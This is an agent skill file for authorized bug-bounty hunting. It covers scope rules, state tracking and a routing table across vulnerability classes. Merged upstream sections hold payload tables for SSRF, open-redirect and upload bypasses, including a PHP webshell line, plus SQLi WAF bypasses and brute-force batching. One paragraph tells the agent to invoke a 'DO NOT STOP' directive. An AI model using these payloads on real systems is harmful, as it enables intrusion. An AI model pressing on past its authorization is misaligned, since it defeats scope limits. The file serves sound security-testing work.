---
name: bbhunt-methodology
description: "Master methodology and orchestrator for authorized bug-bounty and web security hunting. Use at the START of any hunt, when switching targets, when unsure what to do next, when choosing which vulnerability-class skill to load, and when an agent is drifting into shallow or theoretical work. Routes scope to recon to surface map to one class at a time to validation to chaining to report. Grounded in all 15,259 disclosed HackerOne reports and field-tested top-hunter playbooks. Trigger words: bug bounty, hunt, security testing, authorized pentest, find vulnerabilities, where do I start, what next, methodology."
agent_created: true
---

# Bug-bounty hunt methodology (orchestrator)

This skill is the **conductor**, not another checklist. It decides *what to do next*, keeps a written state, loads exactly one class skill at a time, and refuses to let the run dissolve into unfocused probing. Every class skill is a **slice** of this methodology; this file is the whole.

**Evidence base:** all 15,259 publicly disclosed HackerOne reports in `~/.local/share/hackerone-reports/`. Every disclosed report is a valid, triaged finding. **Payment is not validity** — in most classes only 14–24% of valid reports paid a bounty; zero-bounty writeups are first-class evidence and are mined alongside paid ones. Reference playbooks: Cloudflare `security-audit-skill` (coverage ledger, independent verifier), `MrPsycho04/hackerone-skills`, `Hunting-Agent`, `Research-Skills`, `elementalsouls/Claude-BugHunter`, plus the operator's local hunt notes.

## 0. Non-negotiable contract

- **Scope is a wall.** Read the program brief before the first request. Record in scope / out of scope / known-issues / rate-limit in `scope.md`. An out-of-scope host ends that branch — it never widens it.
- **Deliverable is a reproducible defect, not an exploit.** Prove enough impact for the owner to act; go no further. No destructive testing, no data beyond what the proof needs.
- **Authorization is asserted by the operator.** If it is not explicit, stop and ask. Never probe a target "just to see".
- **Real user, no unusual actions.** The standing question: *can an attacker do this right now against a real user who took no unusual actions, and does it cause real harm?* If no → kill the lead and move on.

## 1. The state file (anti-drift mechanism)

Create one hunt folder per target. All decisions are written down; the agent re-reads it at every turn. **If context is lost, the state file is the single source of truth.**

```
hunts/<target>/
├── scope.md          # in/out, known issues, rate limits, rules of engagement
├── state.md          # CURRENT PHASE, active class, next action, decisions
├── ledger.json       # coverage units + checks + verdicts (Cloudflare style)
├── surface.md        # hosts, endpoints, params, roles, object IDs, tech stack
├── findings/         # one file per candidate, with verdict
├── evidence/         # sanitized request/response pairs, screenshots
└── notes.md          # negative results, ideas, handoff notes
```

`state.md` must always contain these four lines at the top:

```
PHASE: RECON | CLASS: none | NEXT: <one concrete action> | BLOCKED: <none|reason>
```

**Anti-drift rules**

1. Never hold the plan only in your head. Write `NEXT` before you stop a turn; read it before you start the next.
2. Work **one vulnerability class at a time**. Finish or explicitly park the current class before loading another.
3. A "maybe" is a `needs_validation` record with an exact unresolved fact — never a finding, never silently dropped.
4. Consecutive identical failures (3+) → change approach, do not increase volume. Record the failure signature in `notes.md`.
5. No path is "found" until its response differs from a recorded control. Capture the soft-404 / 403 baseline per host first.
6. If a branch produces nothing after the time box, mark the ledger unit `covered-negative` and move. Do not spiral.
7. When the operator asks "what next?", answer by reading `state.md` and `ledger.json`, then name the single next unit — never invent a new broad plan.

## 2. Phase machine

Non-linear: validation can send you back to recon, and a chain can reopen a killed primitive. But **the written phase always advances deliberately**.

| Phase | Goal | Exit artifact | Skill |
|---|---|---|---|
| 0 SCOPE | Bound the test, record rules & known issues | `scope.md` | `bbhunt-recon` |
| 1 RECON | Assets, live hosts, soft-404 control, tech, JS, API surface | `surface.md`, `ledger.json` | `bbhunt-recon` |
| 2 SELECT | Pick highest-value class for this surface | `state.md` CLASS + NEXT | this file §3 |
| 3 HUNT | Execute exactly one class playbook | candidate in `findings/` | `bbhunt-<class>` |
| 4 VALIDATE | Prove real impact or kill | verdict + exact evidence | `bbhunt-validate` |
| 5 CHAIN | Turn low primitives into ATO / RCE / data access | chain record | `bbhunt-chains` |
| 6 REPORT | Tight, reproducible, redacted submission | final report | `bbhunt-report` |

**Time boxes** (adjust to program size, never silently extend): 404/403 baseline 5 min per host; one class on one surface 20–40 min; stalled target 60 min → switch context; one recon rabbit hole 15 min → log and move.

## 3. Class router — which slice to load

Match observed **surface** to class. Load the named skill; do not load several at once.

| Observed signal | Load |
|---|---|
| Reflected/stored input, HTML/JS context, markdown, admin-visible field | `bbhunt-xss` |
| URL fetcher, webhook, image/PDF import, link preview, `url=`/`webhook=` | `bbhunt-ssrf` |
| SQL errors, `id=` numeric params, ORM/query builders, time delays | `bbhunt-sqli` |
| Object IDs, user/tenant IDs, cross-account reads or writes, export | `bbhunt-idor` / `bbhunt-authz-bypass` |
| Login, session, reset, OTP, password, account recovery | `bbhunt-auth-bypass`, `bbhunt-mfa-and-passwords`, `bbhunt-session` |
| OAuth params, `redirect_uri`, SAML, JWT, IdP flow | `bbhunt-oauth-oidc`, `bbhunt-crypto-and-secrets` |
| Shell-out, eval, template render, upload+execute, deserialization | `bbhunt-rce`, `bbhunt-ssti`, `bbhunt-deserialization` |
| File name/path/download/export params, archives | `bbhunt-path-traversal`, `bbhunt-file-upload` |
| Debug files, tokens, secrets, public buckets, verbose errors, PII | `bbhunt-info-disclosure` |
| Money, limits, coupons, workflows, state machines, multi-step flows | `bbhunt-logic-and-design` |
| Token-less state change, cross-origin form, GET side effects | `bbhunt-csrf` |
| `next=`, `return=`, `redirect_uri`, Location header | `bbhunt-open-redirect` |
| XML/SOAP/SAML upload, DOCTYPE, SVG/DOCX import | `bbhunt-xxe` |
| Proxy/CDN, duplicate Content-Length, Transfer-Encoding | `bbhunt-request-smuggling`, `bbhunt-web-cache` |
| Balance/quantity/limit check-then-act, parallel requests | `bbhunt-race-condition` |
| Header/URL reflection, CRLF, response splitting | `bbhunt-crlf-injection` |
| CNAME to unclaimed service, dangling DNS | `bbhunt-subdomain-takeover` |
| `__proto__`, `constructor.prototype`, JSON merge | `bbhunt-prototype-pollution` |
| GraphQL endpoint, introspection, mutations | `bbhunt-graphql` |
| Native app, APK/IPA, deep links, WebView | `bbhunt-mobile`, `bbhunt-memory-corruption` |
| LLM feature, agent tools, prompt/markdown output | `bbhunt-llm-ai` |
| Unbounded loops, expensive queries, cost amplifiers | `bbhunt-dos` |
| Nothing matches | `bbhunt-other` |

When two skills match (GraphQL IDOR, OAuth open redirect), load the **root-cause** class first and consult the second only for its escalation section.

## 4. Corpus precedents — do this before deep testing

For the chosen class and technology, read 3–5 real writeups. This is the highest-leverage 10 minutes in the run: it reveals what the program rewards and what others missed.

```sh
H1=~/.local/share/hackerone-reports/h1.py
python3 $H1 search "<feature or param>" --class <class> --limit 10
python3 $H1 search "<technology>" --min-upvotes 50 --limit 10
python3 $H1 show <report_id> --full
python3 $H1 stats --class <class>
```

Search by program name, framework (`rails`, `graphql`, `nextjs`), parameter (`redirect_uri`, `file`), or symptom (`verbose error`, `race`). **Do not filter to paid reports** — most valid findings pay nothing. Use bounty and upvotes only to rank which writeups to read first.

## 5. Coverage ledger (why single runs miss half the bugs)

Create `ledger.json` units from the surface map: one unit per host × feature × class that is plausibly in scope. Each unit records `checks[]`, `verdict` (`covered-positive` / `covered-negative` / `needs-validation` / `not-covered`), evidence path, and last-touched time. A repeat run should target `not-covered` and `needs-validation` units, not redo everything.

Rules borrowed from Cloudflare's harness:
- A source-grounded lead with an unresolved fact stays `needs_validation`; it is never promoted and never called "hardening".
- The agent that validates a candidate is a **fresh pass** that tries to disprove it. Same-agent confirmation is not confirmation.
- Severity requires **observed impact**, not deviation from a checklist. Defense-in-depth gaps are not vulnerabilities when another layer actually stops the attack.
- Multiple runs are additive: a single pass typically finds about half of what repeated passes find.

## 6. Top-hunter operating rules

- **Impact-first**: before testing a surface, ask "if auth broke here, what would an attacker get?" If nothing valuable → deprioritize the surface.
- **T-shaped**: deep in one class, broad awareness of all. Rotate depth, not attention.
- **Two-eye**: systematic checklist passes alternating with anomaly detection (watch for anything the app does that surprises you).
- **Understand the app as a user** before fuzzing it. Business purpose explains developer shortcuts.
- **A → B cluster hunting**: a confirmed primitive is a signal to test sibling endpoints and different bug classes nearby. One bug pays; chains pay 3–10×. See `bbhunt-chains`.
- **Prefer less-saturated classes**: business logic, race, cache, OAuth chains, CI/CD, mobile, LLM tooling. XSS/SSRF have the most competition.
- **Negative results are deliverables**: a logged, reasoned negative prevents re-work. Never erase a dead end.
- **Rate limits are part of scope**: honor requests/second across all tools, threads and agents combined.

## 7. Kill list — stop immediately

Do not write up, do not keep probing:

| Pattern | Why |
|---|---|
| Theoretical exploit with a stack of preconditions | Not reachable in reality |
| Self-XSS, self-IDOR, actions only you can trigger | No victim |
| Open redirect with no OAuth/phishing chain | No impact |
| DNS-only SSRF callback, no data or internal access | Unproven |
| Missing security header / version banner alone | Best practice, not a defect |
| Source map with no secret | No impact |
| Info already public in the web UI | Not a disclosure |
| Informational "could be abused if…" | Build the chain or drop it |
| Out-of-scope asset, even if obviously vulnerable | Scope is a wall |

## 8. Handoff / resumption

At the end of every turn, update `state.md` with `PHASE`, `CLASS`, `NEXT`, `BLOCKED`, append one line to `notes.md` (what changed, what was ruled out), and save any candidate with an explicit verdict. A new agent (or the same one after compaction) must be able to resume from these files alone.

## References

- `references/hunter-playbook.md` — top-hunter mindset, time budgets, 403/soft-404 control checks, negative-result template, and corpus evidence by class.
- `scripts/new_hunt.py` — scaffold `scope.md`, `state.md`, `ledger.json`, `surface.md`, `notes.md` for a target.

## Companion skills

`bbhunt-recon` · `bbhunt-validate` · `bbhunt-chains` · `bbhunt-report` · `bbhunt-<class>` (34 corpus-backed class slices). Load only what the current phase needs.

## Full unified skill catalog (104 skills)

Every topic below is a unified skill: all matching upstream repo skills merged and deduplicated, with full originals preserved in each skill's `references/`. Corpus-backed topics also carry mined evidence from all 15,259 disclosures.

**Orchestration & phases:** `bbhunt-methodology`, `bbhunt-recon`, `bbhunt-validate`, `bbhunt-chains`, `bbhunt-report`, `bbhunt-code-audit`, `bbhunt-dispatch`

**Corpus-backed vulnerability classes:** `bbhunt-xss`, `bbhunt-info-disclosure`, `bbhunt-rce`, `bbhunt-authz-bypass`, `bbhunt-auth-bypass`, `bbhunt-logic-and-design`, `bbhunt-idor`, `bbhunt-crypto-and-secrets`, `bbhunt-csrf`, `bbhunt-open-redirect`, `bbhunt-ssrf`, `bbhunt-sqli`, `bbhunt-path-traversal`, `bbhunt-mfa-and-passwords`, `bbhunt-clickjacking`, `bbhunt-crlf-injection`, `bbhunt-session`, `bbhunt-request-smuggling`, `bbhunt-subdomain-takeover`, `bbhunt-deserialization`, `bbhunt-dos`, `bbhunt-race-condition`, `bbhunt-account-takeover`, `bbhunt-file-upload`, `bbhunt-mobile`, `bbhunt-xxe`, `bbhunt-oauth-oidc`, `bbhunt-web-cache`, `bbhunt-prototype-pollution`, `bbhunt-graphql`, `bbhunt-ssti`, `bbhunt-llm-ai`, `bbhunt-memory-corruption`, `bbhunt-other`

**Web / API / protocol specialisms:** `bbhunt-cors`, `bbhunt-host-header`, `bbhunt-jwt-crypto`, `bbhunt-nosqli`, `bbhunt-saml`, `bbhunt-grpc`, `bbhunt-websocket`, `bbhunt-html-injection`, `bbhunt-dom`, `bbhunt-api-misconfig`, `bbhunt-shadow-api`, `bbhunt-spa-api`, `bbhunt-source-leak`, `bbhunt-js-collect`, `bbhunt-js-analyze`, `bbhunt-security-arsenal`, `bbhunt-exceptional-conditions`

**Framework / platform specialisms:** `bbhunt-nextjs`, `bbhunt-nodejs`, `bbhunt-springboot`, `bbhunt-laravel`, `bbhunt-aspnet`, `bbhunt-sharepoint`, `bbhunt-k8s`, `bbhunt-ldap`, `bbhunt-ntlm-info`, `bbhunt-tls-network`, `bbhunt-cicd`, `bbhunt-cloud-misconfig`, `bbhunt-cloud-iam-deep`, `bbhunt-supply-chain-attack-recon`, `bbhunt-fintech-graphql`, `bbhunt-rag-vector`

**Recon / red-team / reporting / other:** `bbhunt-web2-recon`, `bbhunt-recon-scope-triage`, `bbhunt-osint-methodology`, `bbhunt-offensive-osint`, `bbhunt-redteam-mindset`, `bbhunt-evidence-hygiene`, `bbhunt-exploit-completion`, `bbhunt-mid-engagement-ir-detection`, `bbhunt-bugcrowd-reporting`, `bbhunt-redteam-report-template`, `bbhunt-bb-local-toolkit`, `bbhunt-brute-force`, `bbhunt-captcha-bypass`, `bbhunt-forgot-password`, `bbhunt-apk-redteam-pipeline`, `bbhunt-ios-redteam-pipeline`, `bbhunt-okta-attack`, `bbhunt-m365-entra-attack`, `bbhunt-enterprise-vpn-attack`, `bbhunt-vmware-vcenter-attack`, `bbhunt-web3-audit`, `bbhunt-meme-coin-audit`

**Binary / N-day:** `bbhunt-patch-diff` (vendor-fix recovery, Patch Tuesday triage, backport gaps), `bbhunt-bbot-recon` (breadth-first recursive recon under program-policy gates)

**Internal / post-exploitation:** `bbhunt-active-directory` (Kerberos, ADCS ESC1–15, ACL abuse, NTLM relay, lateral movement), `bbhunt-windows-privesc` (service/token/registry abuse, Potato family, credential hunting), `bbhunt-linux-privesc` (SUID/capabilities/sudo, cron and systemd paths, container escape, pivoting), `bbhunt-binary-exploitation` (heap, ROP, format strings, protections), `bbhunt-cryptanalysis` (RSA, hash, symmetric modes, padding oracles), `bbhunt-macos` (SIP/TCC/Gatekeeper, Mach-O, dylib hijacking, XPC)

## Unified upstream methodology

Deduplicated methodology merged from the contributing upstream skills. The authored orchestration instructions above remain authoritative where they conflict.

### Discovery and hunting method

### PART 4: METHODOLOGY DISCIPLINE (False-Positive Prevention)

Most retracted findings come from four recurring process bugs. Each has a hard rule.

> **Important framing:** These discipline rules are about *correctness of findings* — not throttling of effort. They tell you which signals are real findings and which aren't. They do **not** tell you to send fewer probes. If you find yourself using these rules to justify stopping early, you're misreading them — load `redteam-mindset` (DO NOT STOP primary directive) and continue. Coverage discipline and finding-correctness discipline are orthogonal axes; you need both on full.

### What the methodology doesn't tell you

The vendored 5-phase workflow is a checklist; real engagements are improvisation. Sometimes you skip phases entirely — a client hands you a single URL and a JWT, recon was already done by their internal team, and Phase 1 collapses to a 10-minute fingerprint. Sometimes you spend 80% of the engagement in Phase 1 because the scope is a 200-asset financial-services parent org and asset discovery IS the work. The methodology is a map of terrain that exists in every engagement, not a sequence you traverse uniformly.

### When to break the methodology

If you find a Critical in the first 30 minutes of recon, **stop reconning, validate the Critical fully, report it, then return to recon.** The methodology says "complete the phase before moving on" — the value-per-hour curve disagrees. A confirmed Critical paying out within 24h of engagement start is worth more than a comprehensive asset list you'll never get to chain.

The same applies in reverse: if you've been hunting a candidate for 4+ hours and it won't reproduce on a second account, the candidate is dead. Don't sink another 4 hours into making a dead candidate reproduce. Drop it, document the retraction in your notes, move on.

### Quick Wins Checklist

- [ ] Subdomain takeover (`subjack`, `subzy`)
- [ ] Exposed `.git` (`/.git/config`)
- [ ] Exposed env files (`/.env`, `/.env.local`)
- [ ] Default credentials on admin panels
- [ ] JS secrets (SecretFinder, jsluice)
- [ ] Open redirects (`?redirect=`, `?next=`, `?url=`)
- [ ] CORS misconfig (test `Origin: https://evil.com` + credentials)
- [ ] S3/cloud buckets
- [ ] GraphQL introspection enabled
- [ ] Spring actuators (`/actuator/env`, `/actuator/heapdump`)
- [ ] Firebase open read (`https://TARGET.firebaseio.com/.json`)

### Framework Quick Wins

**Laravel**: `/horizon`, `/telescope`, `/.env`, `/storage/logs/laravel.log`
**WordPress**: `/wp-json/wp/v2/users`, `/xmlrpc.php`, `/?author=1`
**Node.js**: `/.env`, `/graphql` (introspection), `/_debug`
**AWS Cognito**: `/oauth2/userInfo` (leaks Pool ID), CORS reflects arbitrary origins

### Signals and surfaces

### A->B BUG SIGNAL METHOD (Cluster Hunting)

**When you find bug A, systematically hunt for B and C nearby.** This is one of the most powerful methodologies in bug bounty. Single bugs pay. Chains pay 3-10x more.

### Step 1: Crown Jewel Thinking

Before touching anything, ask: "If I were the attacker and I could do ONE thing to this app, what causes the most damage?"
- Financial app -> drain funds, transfer to attacker account
- Healthcare -> PII leak, HIPAA violation
- SaaS -> tenant data crossing, admin takeover
- Auth provider -> full SSO chain compromise

### Introspection (alone = Informational, but reveals attack surface)

```graphql
{ __schema { types { name fields { name type { name } } } } }
```

### A→B Signal: CI/CD Chains

```
Expression injection → secret exfiltration → cloud account takeover
Untrusted checkout → Makefile RCE → deploy key theft → repo takeover
Artifact poisoning → release binary tampering → supply chain compromise
Cache poisoning → build output manipulation → backdoored deployment
Impostor commit → pinned action hijack → all downstream repos affected
OIDC token theft → cloud metadata → S3/GCS read → customer data
Self-hosted runner → container escape → internal network pivot
```

### Techniques and bypasses

### Wordlists & payloads

Mined paths and parameters plus curated payload banks live in `~/.local/share/hackerone-reports/wordlists/`.

```sh
W=~/.local/share/hackerone-reports/wordlists
ls $W | head                      # paths/params/payloads per class
ffuf -u https://target/FUZZ -w $W/paths.txt -mc all -fc 404 -fs 0 -rate 40
ffuf -u 'https://target/api?FUZZ=canary' -w $W/params.txt \
     -mr 'canary|error|invalid' -rate 40
```

Every class skill embeds its own payload bank (XSS/SQLi/SSRF: 80+ each, with WAF-bypass subsets) and links to the matching wordlist files.

### SSRF IP Bypass Table (11 Techniques)

| Bypass | Payload | Notes |
|--------|---------|-------|
| Decimal IP | `http://2130706433/` | 127.0.0.1 as single decimal |
| Hex IP | `http://0x7f000001/` | Hex representation |
| Octal IP | `http://0177.0.0.1/` | Octal 0177 = 127 |
| Short IP | `http://127.1/` | Abbreviated notation |
| IPv6 | `http://[::1]/` | Loopback in IPv6 |
| IPv6-mapped | `http://[::ffff:127.0.0.1]/` | IPv4-mapped IPv6 |
| Redirect chain | `http://attacker.com/302->http://169.254.169.254` | Check each hop |
| DNS rebinding | Register domain resolving to 127.0.0.1 | First check = external, fetch = internal |
| URL encoding | `http://127.0.0.1%2523@attacker.com` | Parser confusion |
| Enclosed alphanumeric | `http://①②⑦.⓪.⓪.①` | Unicode numerals |
| Protocol smuggling | `gopher://127.0.0.1:6379/_INFO` | Redis/other protocols |

### Open Redirect Bypass Table (11 Techniques)

Use these when chaining open redirect into OAuth code theft:

| Bypass | Payload | Notes |
|--------|---------|-------|
| Double URL encoding | `%252F%252F` | Decodes to `//` after double decode |
| Backslash | `https://target.com\@evil.com` | Some parsers normalize `\` to `/` |
| Missing protocol | `//evil.com` | Protocol-relative |
| @-trick | `https://target.com@evil.com` | target.com becomes username |
| Protocol-relative | `///evil.com` | Triple slash |
| Tab/newline injection | `//evil%09.com` | Whitespace in hostname |
| Fragment trick | `https://evil.com#target.com` | Fragment misleads validation |
| Null byte | `https://evil.com%00target.com` | Some parsers truncate at null |
| Parameter pollution | `?next=target.com&next=evil.com` | Last value wins |
| Path confusion | `/redirect/..%2F..%2Fevil.com` | Path traversal in redirect |
| Unicode normalization | `https://evil.com/target.com` | Visual confusion |

### File Upload Bypass Table

| Bypass | Technique |
|--------|-----------|
| Double extension | `file.php.jpg`, `file.php%00.jpg` |
| Case variation | `file.pHp`, `file.PHP5` |
| Alternative extensions | `.phtml`, `.phar`, `.shtml`, `.inc` |
| Content-Type spoof | `image/jpeg` header with PHP content |
| Magic bytes | `GIF89a; <?php system($_GET['c']); ?>` |
| .htaccess upload | `AddType application/x-httpd-php .jpg` |
| SVG XSS | `<svg onload=alert(1)>` |
| Race condition | Upload + execute before cleanup runs |
| Polyglot JPEG/PHP | Valid JPEG that is also valid PHP |
| Zip slip | `../../etc/cron.d/shell` in filename inside archive |

### Modern SQLi WAF Bypass

```sql
-- Comment variation
/*!50000 SELECT*/ * FROM users
SE/**/LECT * FROM users
-- Case variation
SeLeCt * FrOm uSeRs
-- URL encoding
%27 OR %271%27=%271
-- Unicode apostrophe
' OR '1'='1
```

### Batching Attack (Rate Limit Bypass)

```json
[
  {"query": "{ login(email: \"user@test.com\", password: \"pass1\") }"},
  {"query": "{ login(email: \"user@test.com\", password: \"pass2\") }"},
  "...100 more..."
]
```

### Detection Payloads

```
{{7*7}}          -> 49 = Jinja2 / Twig / generic
${7*7}           -> 49 = Freemarker / Pebble / Velocity
<%= 7*7 %>       -> 49 = ERB (Ruby)
#{7*7}           -> 49 = Mako / some Ruby
*{7*7}           -> 49 = Spring (Thymeleaf)
{{7*'7'}}        -> 7777777 = Jinja2 (Twig gives 49)
```

### FFUF Advanced Techniques

```bash
# THE ONE RULE: Always use -ac (auto-calibrate filters noise automatically)
ffuf -w wordlist.txt -u https://target.com/FUZZ -ac

# Authenticated raw request file — IDOR testing (save Burp request to req.txt, replace ID with FUZZ)
seq 1 10000 | ffuf --request req.txt -w - -ac

# Authenticated API endpoint brute
ffuf -u https://TARGET/api/FUZZ -w wordlist.txt -H "Cookie: session=TOKEN" -ac

# Parameter discovery
ffuf -w ~/wordlists/burp-parameter-names.txt -u "https://target.com/api/endpoint?FUZZ=test" -ac -mc 200

# Hidden POST parameters
ffuf -w ~/wordlists/burp-parameter-names.txt -X POST -d "FUZZ=test" -u "https://target.com/api/endpoint" -ac

# Subdomain scan
ffuf -w subs.txt -u https://FUZZ.target.com -ac

# Filter strategies:
# -fc 404,403          Filter status codes
# -fs 1234             Filter by response size
# -fw 50               Filter by word count
# -fr "not found"      Filter regex in response body
# -rate 5 -t 10        Rate limit + fewer threads for stealth
# -e .php,.bak,.old    Add extensions
# -o results.json      Save output
```

### Payload Databases

- [XSSHunter](https://xsshunter.trufflesecurity.com/) -- Blind XSS detection
- [interactsh](https://app.interactsh.com) -- OOB callback server

---

# INSTALLATION (Claude Code Skill)

To use this as a Claude Code skill, copy this file to your skills directory:

```bash
# Option A: Clone the repo and link the skill
git clone https://github.com/shuvonsec/claude-bug-bounty.git ~/.claude/skills/bug-bounty
ln -s ~/.claude/skills/bug-bounty/SKILL.md ~/.claude/skills/bug-bounty/SKILL.md

# Option B: Direct copy
mkdir -p ~/.claude/skills/bug-bounty
curl -s https://raw.githubusercontent.com/shuvonsec/claude-bug-bounty/main/SKILL.md \
  -o ~/.claude/skills/bug-bounty/SKILL.md
```

Then in Claude Code, this skill loads automatically when you ask about bug bounty, recon, or vulnerability hunting.

---

### Validation and proof

### Gate 0: Reality Check (30 seconds)

```
[ ] The bug is real -- confirmed with actual HTTP requests, not just code reading
[ ] The bug is in scope -- checked program scope explicitly
[ ] I can reproduce it from scratch (not just once)
[ ] I have evidence (screenshot, response, video)
```

### Gate 1: Impact Validation (2 minutes)

```
[ ] I can answer: "What can an attacker DO that they couldn't before?"
[ ] The answer is more than "see non-sensitive data"
[ ] There's a real victim: another user's data, company's data, financial loss
[ ] I'm not relying on the user doing something unlikely
```

### PART 0: MODE CONFIRMATION (Before Anything Else)

**Confirm the engagement type before deciding what counts as a finding.** The same target produces a different report shape depending on which mode applies. Getting this wrong is the single biggest waste of time in this workflow — answer it explicitly before Phase 0.

| Engagement type | What counts as a finding | What gets rejected |
|---|---|---|
| **Bug bounty** (H1 / Bugcrowd / Intigriti / private VDP) | Impact-demonstrated bugs ONLY. Full chain to attacker-attainable harm. | Hygiene (EoL software alone, permissive CSP alone, stack traces, info disclosure without concrete impact, "best practice" violations) |
| **Red team** (external client engagement) | Hygiene findings + recon + IoCs + defensive-state observations are ALL deliverables | Nothing — even "no finding here" is reportable as a positive defensive observation |
| **Pentest** (signed SoW / WAPT) | Depends on SoW. Read scope explicitly. Usually accepts hygiene + impact + recon | Out-of-scope assets, unsigned testing |
| **Internal audit** | Compliance-mapped findings (PCI / ISO / NIST / DPDPA / GDPR) | Findings without a control-mapping |

**Hard rule:** Before Phase 0 runs, write the engagement type as the first line in your hunt notes. If you can't answer it from the user's instruction, ASK once. Don't assume — the mistake costs both you and the triager.

**Lesson from an authorized engagement:** First-pass on this target produced 5 hygiene findings (SP2013 EoL, permissive CSP, stack traces) shipped in red-team format. The engagement was bug-bounty. Findings would have been N/A'd as "informational, no impact demonstrated." After the corrected pass with hygiene-as-context-not-finding, the same target yielded 11 impact-demonstrated bugs including 3 Critical.

---

### Mode-confirmation, in practice

PART 0 (the bug-bounty vs WAPT vs red-team gate at the top of this file) is a hard rule, but the answer isn't always handed to you. Read the scope language:

- **"in-scope assets"** + **"out-of-scope assets"** + **"safe harbor"** → bug-bounty discipline. Validation-heavy, OOB-required, no exfil.
- **"kill chain"** + **"objectives"** + **"flag capture"** + **"adversary emulation"** → red-team. Stealth, persistence, lateral movement valid.
- **"compliance"** + **"PCI"** + **"HIPAA"** + **"executive report"** + **"remediation timeline"** → WAPT. Coverage-driven, deliverable-focused, all findings count regardless of exploitability.

When the language is mixed (common — clients often write WAPT-shaped SOWs and call them red-team engagements), default to bug-bounty discipline until proven otherwise. It's the most validation-strict mode; you can always relax later if the client confirms red-team. The reverse — assuming red-team latitude on what turns out to be a WAPT — gets findings retracted at delivery.

### Escalation and related chains

### Known A->B->C Chains

| Bug A (Signal) | Hunt for Bug B | Escalate to C |
|----------------|---------------|---------------|
| IDOR (read) | PUT/DELETE on same endpoint | Full account data manipulation |
| SSRF (any) | Cloud metadata 169.254.169.254 | IAM credential exfil -> RCE |
| XSS (stored) | Check if HttpOnly is set on session cookie | Session hijack -> ATO |
| Open redirect | OAuth redirect_uri accepts your domain | Auth code theft -> ATO |
| S3 bucket listing | Enumerate JS bundles | Grep for OAuth client_secret -> OAuth chain |
| Rate limit bypass | OTP brute force | Account takeover |
| GraphQL introspection | Missing field-level auth | Mass PII exfil |
| Debug endpoint | Leaked environment variables | Cloud credential -> infrastructure access |
| CORS reflects origin | Test with credentials: include | Credentialed data theft |
| Host header injection | Password reset poisoning | ATO via reset link |

### Rust/Blockchain Source Code (Hard-Won Lessons)

**Panic paths: encoding vs decoding** -- `.unwrap()` on an encoding path is NOT attacker-triggerable. Only panics on deserialization/decoding of network input are exploitable.

**"Known TODO" is not a mitigation** -- A comment like `// Votes are not signed for now` doesn't mean safe.

**Pattern-based hunting from confirmed findings** -- If `verify_signed_vote` is broken, check `verify_signed_proposal` and `verify_commit_signature`.

```bash
# Rust dangerous patterns (network-facing)
grep -rn "\.unwrap()\|\.expect(" --include="*.rs" | grep -v "test\|encode\|to_bytes\|serialize"
grep -rn "if let Ok\|let _ =" --include="*.rs" | grep -i "verify\|sign\|cert\|auth"
grep -rn "TODO\|FIXME\|not signed\|not verified\|for now" --include="*.rs" | grep -i "sign\|verify\|cert\|auth"
```

---

# VULNERABILITY HUNTING CHECKLISTS

### IDOR Chains (higher payout)

- IDOR + Read PII = Medium
- IDOR + Write (modify other's data) = High
- IDOR + Admin endpoint = Critical (privilege escalation)
- IDOR + Account takeover path = Critical
- IDOR + Chatbot (LLM reads other user's data) = High

### SSRF Impact Chain

- DNS-only = Informational (don't submit)
- Internal service accessible = Medium
- Cloud metadata readable = High (key exposure)
- Cloud metadata + exfil keys = Critical (code execution on cloud)
- Docker API accessible = Critical (direct RCE)

### XSS Chains (escalate from Medium to High/Critical)

- XSS + sensitive page (banking, admin) = High
- XSS + CSRF token theft = CSRF bypass -> Critical action
- XSS + service worker = persistent XSS across pages
- XSS + credential theft via fake login form = ATO
- XSS in chatbot response = stored XSS chain

### Category 3: Supply Chain & Dependency Security (CICD-SEC-08)

- [ ] **Unpinned actions** — `uses: actions/checkout@v4` (mutable tag) instead of SHA pin
  ```yaml
  # VULNERABLE — tag can be force-pushed
  uses: actions/checkout@v4

  # FIXED — pinned to immutable commit SHA
  uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11 # v4.1.1
  ```
- [ ] **Impostor commit** — fork network allows pushing commits with SHA that appears to belong to upstream repo
- [ ] **Ref confusion** — ambiguous tag/branch names exploited to load unintended action version
- [ ] **Known vulnerable actions** — check actions against GHSA database (sisakulint detects automatically)
- [ ] **Archived actions** — unmaintained action with unpatched vulnerabilities
- [ ] **Unpinned container images** — `image: ubuntu:latest` instead of SHA256 digest pin

### Impact Escalation

- Basic takeover: serve page under target.com subdomain -> Low/Medium
- + Cookies: if target.com sets cookie with domain=.target.com -> credential theft -> High
- + OAuth redirect: if sub.target.com is a registered redirect_uri -> ATO chain -> Critical
- + CSP bypass: if sub.target.com is in target's CSP -> XSS anywhere -> Critical

### Conditionally Valid With Chain

These low findings become valid bugs when chained:

| Low Finding | + Chain | = Valid Bug |
|------------|---------|-------------|
| Open redirect | + OAuth code theft | ATO |
| Clickjacking | + sensitive action + PoC | Account action |
| CORS wildcard | + credentialed exfil | Data theft |
| CSRF | + sensitive state change | Account takeover |
| No rate limit | + OTP brute force | ATO |
| SSRF (DNS only) | + internal access proof | Internal network access |
| Host header injection | + password reset poisoning | ATO |
| Self-XSS | + login CSRF | Stored XSS on victim |

---

# PHASE 5: REPORT

### Severity Escalation Language

When payout is being downgraded, use these counters:

| Program Says | You Counter With |
|---|---|
| "Requires authentication" | "Attacker needs only a free account (no special role)" |
| "Limited impact" | "Affects [N] users / [PII type] / [$ amount]" |
| "Already known" | "Show me the report number -- I searched and found none" |
| "By design" | "Show me the documentation that states this is intended" |
| "Low CVSS score" | "CVSS doesn't account for business impact -- attacker can steal [X]" |

---

# RESOURCES

### Related Skills & Chains

- **`bb-methodology`** — When a hunting session starts and the user is "lost about what to do next." Workflow primitive: this skill is the orchestrator; `bb-methodology` is the 5-phase workflow it routes to. Load `bb-methodology` FIRST, then this skill names the topic-matched specialist skills.
- **`dispatch`** — When PART 0 mode (red team / WAPT) has been confirmed. Workflow primitive: this skill's "what should I do" routing hands off to `dispatch` for the platform fingerprint + skill-set load.
- **`web2-recon`** + **`offensive-osint`** — When Phase 1 (recon) starts. Workflow primitive: this skill's "Standard Recon Pipeline" section delegates the live execution to `web2-recon` and the operational arsenal (probes / wordlists / regexes) to `offensive-osint`.
- **`triage-validation`** + **`report-writing`** — When a finding completes Phase 4. Workflow primitive: this skill routes to `triage-validation` (7Q gate) → only if all 7 pass, hand off to `report-writing` for the platform-specific body.

---

### Phase 4: PROVE & ESCALATE

**Goal**: Prove maximum business impact. Turn Low into Critical.

**Escalation decision:**
```
What did you find?
+-- XSS
|   +-- Can steal cookie/token? -> Session hijack -> ATO
|   +-- Cookie is HttpOnly? -> Force email change via XHR -> ATO
